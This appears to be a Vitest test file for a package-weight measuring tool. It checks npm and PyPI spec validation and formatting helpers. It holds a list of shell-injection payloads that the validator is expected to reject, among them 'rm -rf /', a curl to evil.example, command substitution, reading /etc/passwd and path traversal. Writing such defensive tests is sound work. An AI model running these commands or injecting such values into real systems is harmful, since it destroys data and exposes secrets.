import { describe, expect, it } from "vitest";
import {
  computeVerdict,
  encodePkgForBadgePath,
  escapeXml,
  formatBytes,
  formatDepCount,
  formatDuration,
  getVerdictBadgeColor,
  getVerdictLabel,
} from "@/lib/format";
import {
  extractPackageFromCommand,
  isValidEcosystem,
  isValidReceiptId,
  validatePackageSpec,
} from "@/lib/validate";

const MB = 1024 * 1024;
const ECOSYSTEMS: Array<"npm" | "pypi"> = ["npm", "pypi"];

describe("validatePackageSpec: valid npm specs", () => {
  it.each(["zod", "lodash", "express"])(
    "accepts unscoped package %s",
    (name) => {
      expect(validatePackageSpec(name, "npm")).toEqual({
        ok: true,
        ecosystem: "npm",
        pkg: name,
        version: "latest",
        installSpec: name,
        requestedSpec: name,
      });
    }
  );

  it.each(["@modelcontextprotocol/server-filesystem", "@playwright/mcp"])(
    "preserves the full scoped name for %s",
    (name) => {
      const result = validatePackageSpec(name, "npm");
      expect(result.ok).toBe(true);
      if (!result.ok) return;
      expect(result.pkg).toBe(name);
      expect(result.version).toBe("latest");
      expect(result.installSpec).toBe(name);
    }
  );

  it("accepts exact versions and dist-tags", () => {
    const scoped = validatePackageSpec(
      "@modelcontextprotocol/server-filesystem@2.4.3",
      "npm"
    );
    expect(scoped.ok).toBe(true);
    if (!scoped.ok) return;
    expect(scoped.pkg).toBe("@modelcontextprotocol/server-filesystem");
    expect(scoped.version).toBe("2.4.3");
    expect(scoped.installSpec).toBe(
      "@modelcontextprotocol/server-filesystem@2.4.3"
    );
    expect(scoped.requestedSpec).toBe(
      "@modelcontextprotocol/server-filesystem@2.4.3"
    );

    const pinned = validatePackageSpec("zod@3.24.0", "npm");
    expect(pinned.ok).toBe(true);
    if (!pinned.ok) return;
    expect(pinned.pkg).toBe("zod");
    expect(pinned.version).toBe("3.24.0");
    expect(pinned.installSpec).toBe("zod@3.24.0");

    const tagged = validatePackageSpec("express@latest", "npm");
    expect(tagged.ok).toBe(true);
    if (!tagged.ok) return;
    expect(tagged.version).toBe("latest");
    // "latest" must never be pinned into the install argument handed to npm.
    expect(tagged.installSpec).toBe("express");
  });
});

describe("validatePackageSpec: valid PyPI specs", () => {
  it("accepts plain names and applies PEP 503 normalization", () => {
    const git = validatePackageSpec("mcp-server-git", "pypi");
    expect(git.ok).toBe(true);
    if (!git.ok) return;
    expect(git.ecosystem).toBe("pypi");
    expect(git.pkg).toBe("mcp-server-git");
    expect(git.installSpec).toBe("mcp-server-git");

    const core = validatePackageSpec("pydantic_core", "pypi");
    expect(core.ok).toBe(true);
    if (!core.ok) return;
    expect(core.pkg).toBe("pydantic-core");
  });

  it("keeps exact PEP 440 pins intact for uv", () => {
    const result = validatePackageSpec("FastAPI==0.115.0", "pypi");
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.ecosystem).toBe("pypi");
    expect(result.pkg).toBe("fastapi");
    expect(result.version).toBe("0.115.0");
    expect(result.installSpec).toBe("fastapi==0.115.0");
  });
});

describe("extractPackageFromCommand", () => {
  it("strips supported CLI prefixes", () => {
    expect(extractPackageFromCommand("npx -y @playwright/mcp")).toBe(
      "@playwright/mcp"
    );
    expect(extractPackageFromCommand("npm install zod")).toBe("zod");
    expect(extractPackageFromCommand("uvx mcp-server-git")).toBe(
      "mcp-server-git"
    );
  });

  it("never bypasses server-side validation", () => {
    const extracted = extractPackageFromCommand("npx -y foo;rm");
    expect(extracted).toBe("foo;rm");
    expect(validatePackageSpec(extracted, "npm").ok).toBe(false);
    expect(validatePackageSpec(extracted, "pypi").ok).toBe(false);
  });
});

const INJECTION_PAYLOADS = [
  "zod; rm -rf /",
  "zod && curl http://evil.example",
  "$(whoami)",
  "`id`",
  "zod | cat /etc/passwd",
  "https://evil.example/pkg.tgz",
  "git+https://github.com/evil/repo.git",
  "file:../secret",
  "../../etc/passwd",
  "--registry=https://evil.example",
  "@scope/",
  "@/pkg",
  "@scope/pkg/subpath",
  "",
  "   ",
  "a".repeat(215),
  "zod\n",
  "zod\0",
  "zod\nrm -rf /",
];

describe("validatePackageSpec: injection and abuse payloads", () => {
  it.each(ECOSYSTEMS)("rejects every payload for ecosystem %s", (ecosystem) => {
    const accepted = INJECTION_PAYLOADS.filter(
      (payload) => validatePackageSpec(payload, ecosystem).ok
    );
    expect(accepted).toEqual([]);
  });

  it("returns a non-empty error message on rejection", () => {
    const result = validatePackageSpec("zod; rm -rf /", "npm");
    expect(result.ok).toBe(false);
    if (result.ok) return;
    expect(result.error.length).toBeGreaterThan(0);
  });

  it("rejects unsupported ecosystems", () => {
    expect(validatePackageSpec("zod", "cargo").ok).toBe(false);
    expect(isValidEcosystem("cargo")).toBe(false);
    expect(isValidEcosystem("npm")).toBe(true);
    expect(isValidEcosystem("pypi")).toBe(true);
  });
});

describe("validatePackageSpec: equality and control-character hardening", () => {
  it("blocks arbitrary '=' while allowing exactly one PyPI '==' pin", () => {
    const npmEquals = [
      "zod=3.24.0",
      "zod==3.24.0",
      "zod@3.24.0=1",
      "zod@latest=x",
    ];
    expect(
      npmEquals.filter((spec) => validatePackageSpec(spec, "npm").ok)
    ).toEqual([]);

    const pypiEquals = [
      "fastapi=0.115.0",
      "fastapi===0.115.0",
      "fastapi==0.1==0.2",
      "fastapi>=0.115.0",
      "fastapi~=0.115",
      "==0.115.0",
      "fastapi==",
    ];
    expect(
      pypiEquals.filter((spec) => validatePackageSpec(spec, "pypi").ok)
    ).toEqual([]);
  });

  it("never silently unpins an explicit non-PEP 440 pin", () => {
    const rejectedPins = [
      "fastapi==latest",
      "fastapi==LATEST",
      "fastapi==nightly",
      "fastapi==latest.0",
      "fastapi==",
    ];
    expect(
      rejectedPins.filter((spec) => validatePackageSpec(spec, "pypi").ok)
    ).toEqual([]);

    // Omitting the pin stays the only way to request the unpinned latest.
    const unpinned = validatePackageSpec("fastapi", "pypi");
    expect(unpinned.ok).toBe(true);
    if (!unpinned.ok) return;
    expect(unpinned.version).toBe("latest");
    expect(unpinned.installSpec).toBe("fastapi");
  });

  it("rejects raw control characters even at the ends of the input", () => {
    const controlPayloads = [
      "zod\n",
      "\nzod",
      "zod\r\n",
      "zod\0",
      "\0zod",
      "zo\td",
      "zod\u001b[31m",
      "zod\u2028",
    ];
    for (const ecosystem of ECOSYSTEMS) {
      expect(
        controlPayloads.filter(
          (payload) => validatePackageSpec(payload, ecosystem).ok
        )
      ).toEqual([]);
    }
  });

  it("rejects control characters in the ecosystem value", () => {
    expect(validatePackageSpec("zod", "npm\n").ok).toBe(false);
    expect(validatePackageSpec("mcp-server-git", "pypi\0").ok).toBe(false);
  });

  it("still tolerates surrounding spaces and the 214-character maximum", () => {
    const padded = validatePackageSpec("  zod  ", "npm");
    expect(padded.ok).toBe(true);
    if (!padded.ok) return;
    expect(padded.pkg).toBe("zod");
    expect(validatePackageSpec("a".repeat(214), "npm").ok).toBe(true);
    expect(validatePackageSpec("a".repeat(215), "npm").ok).toBe(false);
  });
});

describe("isValidReceiptId", () => {
  it("accepts generated base64url ids and rejects traversal or encoded input", () => {
    expect(isValidReceiptId("aB3-_x9Yz0")).toBe(true);
    expect(isValidReceiptId("../../etc/passwd")).toBe(false);
    expect(isValidReceiptId("short")).toBe(false);
    expect(isValidReceiptId("a".repeat(25))).toBe(false);
    expect(isValidReceiptId("id with space")).toBe(false);
    expect(isValidReceiptId("")).toBe(false);
  });
});

describe("formatBytes", () => {
  it("formats bytes, KB, MB and GB", () => {
    expect(formatBytes(0)).toBe("0 B");
    expect(formatBytes(512)).toBe("512 B");
    expect(formatBytes(1536)).toBe("1.5 KB");
    expect(formatBytes(14_889_779)).toBe("14.2 MB");
    expect(formatBytes(1_331_439_862)).toBe("1.24 GB");
  });

  it("falls back to 0 B for negative and non-finite input", () => {
    expect(formatBytes(-1)).toBe("0 B");
    expect(formatBytes(Number.NaN)).toBe("0 B");
    expect(formatBytes(Number.POSITIVE_INFINITY)).toBe("0 B");
  });
});

describe("formatDuration", () => {
  it("formats sub-second and second-scale durations", () => {
    expect(formatDuration(420)).toBe("420 ms");
    expect(formatDuration(2350)).toBe("2.35 s");
    expect(formatDuration(12400)).toBe("12.4 s");
  });

  it("renders an em dash for missing measurements", () => {
    expect(formatDuration(null)).toBe("—");
    expect(formatDuration(undefined)).toBe("—");
  });
});

describe("computeVerdict", () => {
  it("classifies each tier by disk weight", () => {
    expect(computeVerdict(1 * MB, 0, "MEASURED")).toBe("FEATHERWEIGHT");
    expect(computeVerdict(3 * MB, 0, "MEASURED")).toBe("MODERATE");
    expect(computeVerdict(12 * MB, 0, "MEASURED")).toBe("HEAVYWEIGHT");
    expect(computeVerdict(40 * MB, 0, "MEASURED")).toBe("CHONKY");
    expect(computeVerdict(150 * MB, 0, "MEASURED")).toBe("EXTREME");
  });

  it("classifies each tier by dependency count", () => {
    expect(computeVerdict(0, 0, "MEASURED")).toBe("FEATHERWEIGHT");
    expect(computeVerdict(0, 6, "MEASURED")).toBe("MODERATE");
    expect(computeVerdict(0, 30, "MEASURED")).toBe("HEAVYWEIGHT");
    expect(computeVerdict(0, 90, "MEASURED")).toBe("CHONKY");
    expect(computeVerdict(0, 300, "MEASURED")).toBe("EXTREME");
  });

  it("always returns EXTREME for TIMED_OUT_HEAVY regardless of measured size", () => {
    expect(computeVerdict(0, 0, "TIMED_OUT_HEAVY")).toBe("EXTREME");
    expect(computeVerdict(1 * MB, 1, "TIMED_OUT_HEAVY")).toBe("EXTREME");
    expect(computeVerdict(150 * MB, 300, "TIMED_OUT_HEAVY")).toBe("EXTREME");
  });
});

describe("formatDepCount", () => {
  it("pluralizes measured dependency counts", () => {
    expect(formatDepCount(0, "MEASURED")).toBe("0 deps");
    expect(formatDepCount(1, "MEASURED")).toBe("1 dep");
    expect(formatDepCount(18, "MEASURED")).toBe("18 deps");
  });

  it("marks fallback counts as direct-only lower bounds", () => {
    expect(formatDepCount(5, "TIMED_OUT_HEAVY")).toBe("5+ direct deps");
  });
});

describe("escapeXml", () => {
  it("escapes every XML-significant character", () => {
    expect(escapeXml(`<script>alert("x" + 'y') & more</script>`)).toBe(
      "&lt;script&gt;alert(&quot;x&quot; + &apos;y&apos;) &amp; more&lt;/script&gt;"
    );
  });

  it("escapes ampersands exactly once and leaves safe text untouched", () => {
    expect(escapeXml("&amp;")).toBe("&amp;amp;");
    expect(escapeXml("BootTax 14.2 MB")).toBe("BootTax 14.2 MB");
  });
});

describe("encodePkgForBadgePath", () => {
  it("encodes each path segment independently", () => {
    expect(
      encodePkgForBadgePath("@modelcontextprotocol/server-filesystem")
    ).toBe("%40modelcontextprotocol/server-filesystem");
    expect(encodePkgForBadgePath("zod")).toBe("zod");
  });
});

describe("verdict presentation", () => {
  const tiers = [
    "FEATHERWEIGHT",
    "MODERATE",
    "HEAVYWEIGHT",
    "CHONKY",
    "EXTREME",
  ] as const;

  it("labels every tier", () => {
    expect(tiers.map((tier) => getVerdictLabel(tier))).toEqual([
      "FEATHERWEIGHT",
      "MODERATE",
      "HEAVYWEIGHT",
      "CHONKY",
      "EXTREME TAX",
    ]);
  });

  it("gives every tier a distinct hex badge color", () => {
    const colors = tiers.map((tier) => getVerdictBadgeColor(tier));
    for (const color of colors) {
      expect(color).toMatch(/^#[0-9A-F]{6}$/);
    }
    expect(new Set(colors).size).toBe(tiers.length);
  });
});
